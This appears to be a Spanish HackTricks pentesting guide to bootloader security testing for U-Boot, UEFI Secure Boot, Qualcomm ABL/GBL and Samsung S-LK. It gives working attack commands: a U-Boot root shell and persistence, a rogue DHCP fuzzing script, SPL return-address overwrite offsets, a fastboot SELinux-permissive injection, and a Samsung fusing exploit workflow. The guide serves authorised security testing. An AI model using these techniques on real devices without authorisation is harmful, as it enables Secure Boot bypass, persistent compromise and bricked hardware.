# <span class="translation-source-anchor" id="bootloader-testing"></span>Pruebas del cargador de arranque

{{#include ../../banners/hacktricks-training.md}}

Se recomiendan los siguientes pasos para modificar las configuraciones de inicio del dispositivo y probar cargadores de arranque como U-Boot y los de la clase UEFI. Céntrate en conseguir la ejecución temprana de código, evaluar las protecciones de firma y contra la reversión, y aprovechar las rutas de recuperación o de arranque por red.

Relacionado: omisión del arranque seguro de MediaTek mediante la modificación de bl2_ext:

{{#ref}}
android-mediatek-secure-boot-bl2_ext-bypass-el3.md
{{#endref}}

## <span class="translation-source-anchor" id="u-boot-quick-wins-and-environment-abuse"></span>Soluciones rápidas para U-Boot y abuso del entorno

1. Accede al intérprete de comandos
   - Durante el arranque, pulsa una tecla de interrupción conocida (a menudo cualquier tecla, 0, espacio o una secuencia «mágica» específica de la placa) antes de que se ejecute `bootcmd` para acceder al símbolo del sistema de U-Boot.<sup>[[1]](#references)</sup>

2. Inspecciona el estado de arranque y las variables
   - Comandos útiles:
     - `printenv` (volcar el entorno)
     - `bdinfo` (información de la placa y direcciones de memoria)
     - `help bootm; help booti; help bootz` (métodos de arranque del núcleo compatibles)
     - `help ext4load; help fatload; help tftpboot` (cargadores disponibles)

3. Modifica los argumentos de arranque para obtener un intérprete de comandos raíz
   - Añade `init=/bin/sh` para que el núcleo abra un intérprete de comandos en lugar de iniciar el proceso init habitual:
     ```
     # printenv
     # setenv bootargs 'console=ttyS0,115200 root=/dev/mtdblock3 rootfstype=<fstype> init=/bin/sh'
     # saveenv
     # boot    # or: run bootcmd
     ```

4. Arranca por red desde tu servidor TFTP
   - Configura la red y descarga un núcleo o una imagen FIT desde la LAN:
     ```
     # setenv ipaddr 192.168.2.2      # device IP
     # setenv serverip 192.168.2.1    # TFTP server IP
     # saveenv; reset
     # ping ${serverip}
     # tftpboot ${loadaddr} zImage           # kernel
     # tftpboot ${fdt_addr_r} devicetree.dtb # DTB
     # setenv bootargs "${bootargs} init=/bin/sh"
     # booti ${loadaddr} - ${fdt_addr_r}
     ```

5. Guarda los cambios de forma persistente mediante el entorno
   - Si el almacenamiento del entorno no está protegido contra escritura, puedes conservar el control:
     ```
     # setenv bootcmd 'tftpboot ${loadaddr} fit.itb; bootm ${loadaddr}'
     # saveenv
     ```
   - Busca variables como `bootcount`, `bootlimit`, `altbootcmd`, `boot_targets` que influyan en las rutas alternativas. Los valores mal configurados pueden permitir interrumpir repetidamente el arranque y acceder al intérprete de comandos.

6. Comprueba las funciones de depuración o inseguras
   - Busca: `bootdelay` > 0, `autoboot` desactivado, acceso sin restricciones a `usb start; fatload usb 0:1 ...`, posibilidad de usar `loady`/`loads` por serie, `env import` desde medios no confiables y núcleos o discos RAM cargados sin comprobar sus firmas.

7. Pruebas de imágenes y verificación de U-Boot
   - Si la plataforma afirma tener arranque seguro o verificado con imágenes FIT, prueba tanto imágenes sin firmar como imágenes manipuladas:
     ```
     # tftpboot ${loadaddr} fit-unsigned.itb; bootm ${loadaddr}     # should FAIL if FIT sig enforced
     # tftpboot ${loadaddr} fit-signed-badhash.itb; bootm ${loadaddr} # should FAIL
     # tftpboot ${loadaddr} fit-signed.itb; bootm ${loadaddr}        # should only boot if key trusted
     ```
   - La ausencia de `CONFIG_FIT_SIGNATURE`/`CONFIG_(SPL_)FIT_SIGNATURE` o el comportamiento heredado `verify=n` suele permitir arrancar cargas útiles arbitrarias.
   - No te limites a un simple resultado de permitir/denegar: investigaciones recientes sobre FIT demostraron que la propia ruta de verificación puede ser una superficie de ataque previa a la autenticación. Somete a pruebas negativas los datos FIT almacenados externamente (`data-offset`, `data-position`, `data-size`), la selección de configuraciones firmadas, `loadables` y el manejo de overlays / `extra-conf`.
   - Si tienes un árbol de código fuente correspondiente, `test/vboot/vboot_test.sh` es una forma rápida de reproducir el comportamiento de verificación FIT en el sandbox de U-Boot antes de tocar hardware real.<sup>[[10]](#references)</sup>

8. Standard Boot (`bootstd`), `extlinux` y flujos de arranque mediante scripts
   - En las compilaciones modernas de U-Boot, `bootcmd` suele ser simplemente un envoltorio de Standard Boot. Esto significa que los medios de escritura, PXE o la memoria flash SPI pueden convertirse en el verdadero límite de confianza, aunque el entorno visible parezca inofensivo.
   - El método de arranque `extlinux` busca `extlinux/extlinux.conf` en `/` y `/boot`; el método de arranque mediante scripts busca primero `boot.scr.uimg` y luego `boot.scr`. En el arranque por red, el nombre del script puede provenir de `boot_script_dhcp`.
   - Comandos útiles para el triaje:
     ```
     # bootflow scan -l
     # bootflow list
     # bootflow select 0; bootflow info -d
     # bootmeth list
     # bootmeth order "extlinux script pxe"
     ```
   - Casos de abuso que conviene probar: medios USB/SD controlados por un atacante que aparecen antes en `boot_targets`, `/boot/extlinux/extlinux.conf` con permisos de escritura, un servidor TFTP malicioso que proporciona `boot.scr` o la ejecución de scripts desde SPI mediante `script_offset_f`.
   - Si la plataforma depende de la verificación FIT, asegúrate de que las configuraciones estén firmadas en el nivel de configuración y no solo por imagen; `required-mode=all` es más estricto que aceptar cualquier clave requerida individual.

### <span class="translation-source-anchor" id="spl-external-fit-data-copied-before-verification"></span>Datos FIT externos copiados por SPL antes de la verificación

Al cargar FIT en SPL, una firma de configuración intacta no garantiza que los metadatos de la carga útil externa sean seguros. U-Boot excluye `data-position`, `data-offset` y `data-size` de las propiedades de configuración firmadas. En las rutas afectadas de `load_simple_fit()`, SPL obtiene de esos campos un desplazamiento de origen y una longitud de copia, y luego llama a `info->read()` **antes** de comprobar el hash de la imagen. Por tanto, un FIT manipulado en un medio de arranque con permisos de escritura puede sobrescribir RAM sin falsificar una firma. La propiedad firmada `load` normalmente fija el destino, así que primero determina si una copia de tamaño excesivo puede alcanzar la pila u otros datos de control desde esa dirección.<sup>[[15]](#references)[[16]](#references)</sup>

Rastrea el cargador real de la placa y su mapa de memoria en vez de dar por sentado que se trata de una lectura desde flash: el cargador RAM demostrado llegó a `spl_ram_load_read()` y `memcpy()`. En el punto de llamada, registra `fit_offset` y cualquier dirección base FIT que añada el lector, la longitud de bloque del cargador (`spl_get_bl_len(info)`), cualquier alineación específica de la bifurcación, el `read_offset` y el `size` de transferencia resultantes, el destino `src_ptr` y la ubicación de la dirección de retorno guardada. Comprueba si una región de origen mapeada y contigua cubre la distancia de copia necesaria, si se solapa con el destino y si los bytes en la posición de origen pueden proporcionar un puntero a datos FIT controlados por el atacante. La [técnica genérica de sobrescritura parcial de la dirección de retorno](../../binary-exploitation/stack-overflow/ret2win/) se aplica si un puntero completo no puede satisfacer las restricciones de alineación del cargador.<sup>[[16]](#references)</sup>

En la compilación de prueba de AST2600 de 32 bits de los investigadores, `src_ptr` tenía el valor `0x80001000` y la dirección de retorno guardada de `memcpy` estaba en `0x902ffe24`. Usaron una compilación de upstream modificada con los auxiliares de colocación y alineación de la pila de OpenBMC: el lector RAM añadió una base FIT de `0x10000`, y esos auxiliares redondearon hacia abajo el desplazamiento de origen hasta `ARCH_DMA_MINALIGN` (64 bytes). Un puntero little-endian útil en `0x902fffe4` y una copia que terminaba un byte antes modificaron solo los tres bytes inferiores de la dirección de retorno guardada, conservando su byte superior conocido, que era cero. En cambio, el cargador RAM de upstream usa una longitud de bloque de un byte, por lo que esta alineación de 64 bytes y la solución alternativa de sobrescritura parcial no son requisitos generales de SPL. Vuelve a calcular las direcciones, la longitud de bloque del cargador y el alcance de la copia para cada compilación. En el cálculo original que aparece a continuación, `fit_offset` representa la suma efectiva de la base FIT realizada por el lector RAM, no necesariamente el argumento que se pasa a `load_simple_fit()`.<sup>[[16]](#references)</sup>

```text
distance      = saved_return_slot - destination = 0x102fee24
data-position = pointer_slot - distance - fit_offset = 0x7fff11c0
data-size     = distance + 3 = 0x102fee27
```

La corrección upstream limita tanto el `data-size` sin procesar como el tamaño de transferencia **alineado al bloque** antes de `info->read()`. La ruta de superposición pasa la capacidad real del búfer, mientras que otros llamadores usan `CONFIG_SYS_BOOTM_LEN`, que es solo un límite superior aproximado y no demuestra que el destino tenga tanta memoria libre. Al evaluar una bifurcación del proveedor, verifica que esas comprobaciones estén presentes y compara el rango de copia permitido con la pila SPL real de la placa y las regiones reservadas.<sup>[[15]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="network-boot-surface-dhcppxe-and-rogue-servers"></span>Superficie de arranque en red (DHCP/PXE) y servidores maliciosos

9. Fuzzing de parámetros PXE/DHCP
   - El manejo heredado de BOOTP/DHCP de U-Boot ha tenido problemas de seguridad de memoria. Por ejemplo, CVE‑2024‑42040 describe la divulgación de memoria mediante respuestas DHCP manipuladas, que pueden filtrar bytes de la memoria de U-Boot a través de la red.<sup>[[4]](#references)</sup> Prueba las rutas de código DHCP/PXE con valores demasiado largos o casos límite (nombre del archivo de arranque de la opción 67, opciones del proveedor, campos de archivo/nombre del servidor) y observa si se producen bloqueos o filtraciones.
   - Fragmento mínimo de Scapy para someter a estrés los parámetros de arranque durante el inicio por red:
     ```python
     from scapy.all import *
     offer = (Ether(dst='ff:ff:ff:ff:ff:ff')/
              IP(src='192.168.2.1', dst='255.255.255.255')/
              UDP(sport=67, dport=68)/
              BOOTP(op=2, yiaddr='192.168.2.2', siaddr='192.168.2.1', chaddr=b'\xaa\xbb\xcc\xdd\xee\xff')/
              DHCP(options=[('message-type','offer'),
                            ('server_id','192.168.2.1'),
                            # Intentionally oversized and strange values
                            ('bootfile_name','A'*300),
                            ('vendor_class_id','B'*240),
                            'end']))
     sendp(offer, iface='eth0', loop=1, inter=0.2)
     ```
   - Valida también si los campos de nombre de archivo PXE se pasan a la lógica del intérprete de comandos/cargador sin depuración cuando se encadenan con scripts de aprovisionamiento del lado del sistema operativo.

10. Pruebas de inyección de comandos mediante un servidor DHCP malicioso
   - Configura un servicio DHCP/PXE malicioso e intenta inyectar caracteres en los campos de nombre de archivo u opciones para llegar a los intérpretes de comandos en etapas posteriores de la cadena de arranque. El auxiliar DHCP de Metasploit, `dnsmasq` o scripts personalizados de Scapy son buenas opciones. Aísla primero la red del laboratorio.

## <span class="translation-source-anchor" id="soc-rom-recovery-modes-that-override-normal-boot"></span>Modos de recuperación de la ROM del SoC que anulan el arranque normal

Muchos SoC ofrecen un modo «cargador» de BootROM que acepta código por USB/UART incluso cuando las imágenes de la memoria flash no son válidas. Si no se han activado los fusibles de arranque seguro, esto puede permitir la ejecución arbitraria de código en una etapa muy temprana de la cadena.

- NXP i.MX (modo de descarga en serie)
  - Herramientas: `uuu` (mfgtools3) o `imx-usb-loader`.
  - Ejemplo: `imx-usb-loader u-boot.imx` para transferir y ejecutar desde RAM un U-Boot personalizado.
- Allwinner (FEL)
  - Herramienta: `sunxi-fel`.
  - Ejemplo: `sunxi-fel -v uboot u-boot-sunxi-with-spl.bin` o `sunxi-fel write 0x4A000000 u-boot-sunxi-with-spl.bin; sunxi-fel exe 0x4A000000`.
- Rockchip (MaskROM)
  - Herramienta: `rkdeveloptool`.
  - Ejemplo: `rkdeveloptool db loader.bin; rkdeveloptool ul u-boot.bin` para cargar temporalmente un cargador y subir un U-Boot personalizado.

Evalúa si se han programado los eFuses/OTP de arranque seguro del dispositivo. De no ser así, los modos de descarga de BootROM suelen eludir toda verificación de nivel superior (U-Boot, kernel, sistema de archivos raíz) ejecutando directamente desde SRAM/DRAM la carga útil de la primera etapa.

## <span class="translation-source-anchor" id="uefipc-class-bootloaders-quick-checks"></span>Cargadores de arranque UEFI/de clase PC: comprobaciones rápidas

11. Manipulación de la ESP, reversión y pruebas de inscripción de claves
   - Monte la partición del sistema EFI (ESP) y busque componentes del cargador: `EFI/Microsoft/Boot/bootmgfw.efi`, `EFI/BOOT/BOOTX64.efi`, `EFI/ubuntu/shimx64.efi`, `grubx64.efi` y rutas de logotipos del fabricante.
   - Obtenga el estado de Secure Boot y las bases de datos de claves desde el sistema operativo, si es posible:
     ```bash
     mokutil --sb-state
     efi-readvar -v PK
     efi-readvar -v KEK
     efi-readvar -v db
     efi-readvar -v dbx
     ```
   - Si la plataforma está en modo Setup, acepta la inscripción de claves sin autenticación o se entrega con una Platform Key (PK) de prueba o predeterminada (clase PKfail), un administrador local o un atacante con acceso físico puede inscribir su propia KEK/db y mantener Secure Boot aparentemente «habilitado» mientras arranca binarios EFI arbitrarios.<sup>[[3]](#references)</sup>
   - Pruebe a arrancar con componentes de arranque firmados vulnerables conocidos o con versiones anteriores si las revocaciones de Secure Boot (dbx) no están actualizadas. Si la plataforma aún confía en shims o gestores de arranque antiguos, a menudo puede cargar su propio kernel o `grub.cfg` desde la ESP para obtener persistencia.
   - En Windows, los equipos parcheados aún pueden aceptar gestores de arranque firmados vulnerables si el firmante `Microsoft Windows Production PCA 2011` sigue ausente de `dbx` del firmware, como se observó con BlackX.<sup>[[13]](#references)[[14]](#references)</sup> Una omisión al estilo Baton Drop puede inscribir un MOK del atacante; un shim legítimo puede entonces cargar, en arranques posteriores, una carga útil EFI firmada con esa clave.<sup>[[12]](#references)[[13]](#references)</sup> Revocar más adelante el antiguo firmante de Windows no elimina el MOK inscrito, por lo que la vía basada en shim puede persistir si ese shim sigue siendo de confianza.<sup>[[12]](#references)</sup>
   - Antes de probar esta vía de reversión en una máquina UEFI autorizada, compruebe el **estado efectivo de revocación del firmware**, no solo el historial de actualizaciones de Windows.<sup>[[13]](#references)[[14]](#references)</sup> Microsoft proporciona esta comprobación de PowerShell de solo lectura con privilegios elevados para el firmante de 2011 en `dbx`:<sup>[[14]](#references)</sup>
     ```powershell
     [System.Text.Encoding]::ASCII.GetString((Get-SecureBootUEFI dbx).Bytes) -match 'Microsoft Windows Production PCA 2011'
     ```
     `False` es solo un indicio: confirme en un laboratorio recuperable el componente de arranque firmado específico y las demás revocaciones.<sup>[[12]](#references)[[14]](#references)</sup> Una actualización pendiente del registro o un certificado de firma caducado no equivalen a una revocación de `dbx` completada.<sup>[[13]](#references)[[14]](#references)</sup>

12. Pruebas de revocación de shim obsoleto / SBAT / dbx
   - Los shims antiguos firmados por Microsoft y las variantes de fabricantes aún pueden servir como vía de bootkit de tipo BYOVD si las revocaciones están obsoletas. En un laboratorio aislado, coloque en la ESP un shim históricamente vulnerable e intente encadenar la carga de su propio `grubx64.efi` o kernel.<sup>[[11]](#references)</sup>
   - Evaluación rápida:
     ```bash
     sbverify --list shimx64.efi
     objdump -s -j .sbat shimx64.efi | less
     efibootmgr -v
     ```
   - Si el shim sigue ejecutándose pese a figurar en la lista de revocación, el firmware o el sistema operativo tiene actualizaciones de `dbx` obsoletas o confía en un cargador derivado que nunca incorporó las protecciones SBAT de la versión original.

13. Errores de análisis de logotipos de arranque (clase LogoFAIL)
   - Varios firmwares de OEM/IBV eran vulnerables a fallos de análisis de imágenes en DXE que procesan logotipos de arranque. Si un atacante puede colocar una imagen manipulada en la ESP, en una ruta específica del fabricante (p. ej., `\EFI\<vendor>\logo\*.bmp`) y reiniciar, es posible ejecutar código durante el arranque inicial incluso con Secure Boot habilitado. Pruebe si la plataforma acepta logotipos proporcionados por el usuario y si el sistema operativo puede escribir en esas rutas.<sup>[[2]](#references)</sup>


## <span class="translation-source-anchor" id="androidqualcomm-abl--gbl-android-16-trust-gaps"></span>Lagunas de confianza en Android/Qualcomm ABL + GBL (Android 16)

En dispositivos Android 16 que usan ABL de Qualcomm para cargar la **Generic Bootloader Library (GBL)**, compruebe si ABL **autentica** la aplicación UEFI que carga desde la partición `efisp`. Si ABL solo comprueba la **presencia** de una aplicación UEFI y no verifica las firmas, una primitiva de escritura en `efisp` permite la **ejecución de código sin firmar antes de que arranque el sistema operativo** .<sup>[[6]](#references)[[7]](#references)</sup>

Comprobaciones prácticas y vías de abuso:

- **primitiva de escritura de efisp**: Necesitas una forma de escribir una aplicación UEFI personalizada en `efisp` (servicio raíz/privilegiado, error en una aplicación OEM, ruta de recuperación/fastboot). Sin esto, no se puede acceder directamente a la brecha de carga de GBL.<sup>[[6]](#references)</sup>
- **inyección de argumentos OEM de fastboot** (error de ABL): Algunas compilaciones aceptan tokens adicionales en `fastboot oem set-gpu-preemption` y los añaden a la línea de comandos del kernel. Esto puede usarse para forzar SELinux permisivo y permitir la escritura en particiones protegidas:
  ```bash
  fastboot oem set-gpu-preemption 0 androidboot.selinux=permissive
  ```
  Si el dispositivo está actualizado, el comando debería rechazar los argumentos adicionales.<sup>[[5]](#references)[[6]](#references)</sup>
- **Desbloqueo del cargador de arranque mediante indicadores persistentes**: Una carga útil de la etapa de arranque puede cambiar los indicadores persistentes de desbloqueo (p. ej., `is_unlocked=1`, `is_unlocked_critical=1`) para emular `fastboot oem unlock` sin las barreras de aprobación/servidor del OEM. Esto supone un cambio de estado duradero después del siguiente reinicio.<sup>[[6]](#references)</sup>

Notas de defensa y clasificación inicial:

- Confirma si ABL verifica la firma de la carga útil GBL/UEFI de `efisp`. Si no es así, considera `efisp` una superficie de persistencia de alto riesgo.
- Comprueba si se han parcheado los controladores OEM de fastboot de ABL para **validar el número de argumentos** y rechazar los tokens adicionales.<sup>[[8]](#references)[[9]](#references)</sup>

## <span class="translation-source-anchor" id="samsung-s-lk-compressed-download-callback-overwrite-and-key2-fusing"></span>Sobrescritura de la devolución de llamada de descarga comprimida de Samsung S-LK y fusión de KEY2

La PoC de S-LK implementa esta ruta USB local para Exynos `s5e8825` y `s5e9925`; el nombre del modelo por sí solo no basta para determinar la compatibilidad.<sup>[[17]](#references)</sup> Prepara un cargador mediante el protocolo de descarga de Odin, avanza la salida de descarga comprimida hasta que se pueda acceder a la devolución de llamada de respuesta USB y sustituye esa devolución de llamada por un puntero al código preparado.<sup>[[19]](#references)</sup> Su mecanismo de resolución obtiene la devolución de llamada, la disposición del búfer, las rutinas de E/S de bloques y el mapeo ejecutable a partir de la imagen LK proporcionada, y rechaza las disposiciones inesperadas, pero no puede confirmar que el dispositivo ejecute esa misma imagen.<sup>[[18]](#references)</sup> A diferencia de una ruta de descarga de BootROM sin fusibles, este enfoque primero obtiene ejecución de código dentro del cargador de arranque en ejecución y después cambia su estado de confianza.<sup>[[19]](#references)[[21]](#references)</sup>

Usa un archivo de cargador de arranque de fábrica y un PIT del dispositivo compatibles, junto con el material de firma que espera `sign_bl.py`.<sup>[[20]](#references)</sup> El firmador comprueba la identidad del producto BL/PIT y los tamaños de las particiones antes de escribir las salidas vueltas a firmar.<sup>[[20]](#references)</sup> Compila con Cargo el firmador de Android en Rust del repositorio antes de usar el flujo de firma.<sup>[[17]](#references)</sup> El script de compilación invoca el mecanismo de resolución de desplazamientos y empaqueta el cargador de arranque y el PIT para su cargador; no reutilices desplazamientos ni un paquete de otra compilación.<sup>[[22]](#references)</sup> Con acceso libusb al teléfono en modo Odin, el flujo de trabajo documentado es:<sup>[[17]](#references)</sup>

```bash
python3 -m pip install -r requirements.txt
./sign_bl.py --soc s5e8825 BL.tar.md5 device.pit
./build_loader.sh --soc s5e8825 BL_RESIGNED.tar.md5 device_RESIGNED.pit
./flash_and_fuse.py --soc s5e8825
```

El cargador valida el paquete y las correspondencias PIT, llama al servicio OTP para escribir y activar Secure Boot KEY2, después flashea las imágenes del cargador de arranque y el PIT mediante las rutinas de E/S de bloques de LK, con comprobaciones de hash de lectura.<sup>[[21]](#references)</sup> **La operación de fusión precede al flasheo**: un error posterior de flasheo puede dejar cambiado el estado de confianza sin un conjunto completo de imágenes compatibles.<sup>[[21]](#references)</sup> Trata esto como una operación de la cadena de arranque cuya recuperabilidad es delicada, no como un desbloqueo de propósito general para otras plataformas Samsung.<sup>[[17]](#references)[[21]](#references)</sup>

## <span class="translation-source-anchor" id="hardware-caution"></span>Precaución con el hardware

Ten cuidado al interactuar con la memoria flash SPI/NAND durante el arranque temprano (p. ej., al conectar a tierra pines para omitir lecturas) y consulta siempre la hoja de datos de la memoria flash. Los cortocircuitos en el momento incorrecto pueden dañar el dispositivo o el programador.

## <span class="translation-source-anchor" id="notes-and-additional-tips"></span>Notas y consejos adicionales

- Prueba `env export -t ${loadaddr}` y `env import -t ${loadaddr}` para transferir bloques de entorno entre la RAM y el almacenamiento; algunas plataformas permiten importar el entorno desde medios extraíbles sin autenticación.
- Para mantener la persistencia en sistemas basados en Linux que arrancan mediante `extlinux.conf`, suele bastar con modificar la línea `APPEND` (para inyectar `init=/bin/sh` o `rd.break`) en la partición de arranque cuando no se aplican comprobaciones de firma.
- Si el objetivo utiliza actualizaciones de doble ranura / A/B, revisa las técnicas contra la reversión y la desincronización de ranuras en la [visión general del análisis de firmware](README.md) para no pasar por alto brechas de confianza exclusivas del actualizador, fuera del propio cargador de arranque.
- Si el espacio de usuario proporciona `fw_printenv/fw_setenv`, valida que `/etc/fw_env.config` coincida con el almacenamiento real del entorno. Los desplazamientos mal configurados permiten leer o escribir en la región MTD equivocada.

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Metodología de pruebas de seguridad del firmware](https://scriptingxss.gitbook.io/firmware-security-testing-methodology/)
- [2] [Descubriendo LogoFAIL: los peligros del análisis de imágenes durante el arranque del sistema](https://www.binarly.io/blog/finding-logofail-the-dangers-of-image-parsing-during-system-boot)
- [3] [PKfail: las claves de plataforma no confiables socavan el arranque seguro en el ecosistema UEFI](https://www.binarly.io/blog/pkfail-untrusted-platform-keys-undermine-secure-boot-on-uefi-ecosystem)
- [4] [Detalles de CVE-2024-42040](https://nvd.nist.gov/vuln/detail/CVE-2024-42040)
- [5] [Preempted: desbloqueo de Xiaomi mediante dos cadenas sin sanear](https://bestwing.me/preempted-unlocking-xiaomi-via-two-unsanitized-strings.html)
- [6] [Un exploit de Qualcomm Snapdragon 8 Elite GBL permite a los atacantes desbloquear cargadores de arranque](https://www.androidauthority.com/qualcomm-snapdragon-8-elite-gbl-exploit-bootloader-unlock-3648651/)
- [7] [Arquitectura de Generic Bootloader (GBL)](https://source.android.com/docs/core/architecture/bootloader/generic-bootloader)
- [8] [QcomModulePkg: corregir la propagación de entradas no confiables a la línea de comandos del kernel](https://git.codelinaro.org/clo/la/abl/tianocore/edk2/-/commit/f09c2fe3d6c42660587460e31be50c18c8c777ab)
- [9] [QcomModulePkg: añadir una comprobación para el comando set-hw-fence-value](https://git.codelinaro.org/clo/la/abl/tianocore/edk2/-/commit/78297e8cfe091fc59c42fc33d3490e2008910fe2)
- [10] [No apto para arrancar: cómo romper la verificación de firmas FIT de U-Boot](https://www.binarly.io/blog/unfit-to-boot-breaking-u-boots-fit-signature-verification)
- [11] [Nota de vulnerabilidad VU#616257: cargadores shim UEFI firmados por Microsoft vulnerables a la elusión del arranque seguro](https://kb.cert.org/vuls/id/616257)
- [12] [Bootkit UEFI BlackLotus: mito confirmado](https://www.welivesecurity.com/2023/03/01/blacklotus-uefi-bootkit-myth-confirmed/)
- [13] [BlackX: un bootkit UEFI similar a BlackLotus](https://securelist.com/uefi-bootkit-blackx/121539/)
- [14] [Cómo gestionar las revocaciones de Windows Boot Manager para los cambios del arranque seguro](https://support.microsoft.com/en-us/servicing/os/windows/2023/03/how-to-manage-the-windows-boot-manager-revocations-for-secure-boot-changes-associated-with-cve-2023)
- [15] [Parche de U-Boot: limitar el tamaño de los datos externos antes de leerlos](https://github.com/u-boot/u-boot/commit/8f71d7170f5c3abadee45683e35ae6d925b6d417)
- [16] [Beneficios ocultos: elusión de la verificación de firmas en U-Boot SPL](https://www.binarly.io/blog/signature-verification-bypass-in-u-boot-spl)
- [17] [SVE-2026-3546: carga de código sin firmar para S-LK](https://github.com/Gabriel2392/SVE-2026-3546)
- [18] [Resolutor de desplazamientos de plataforma de S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/resolve.py)
- [19] [Cargador Odin y controlador de fusibles de S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/flash_and_fuse.py)
- [20] [Flujo de trabajo de firma del cargador de arranque y PIT de S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/sign_bl.py)
- [21] [Carga útil del cargador de S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/loader/payload.c)
- [22] [Script de compilación del cargador de S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/build_loader.sh)
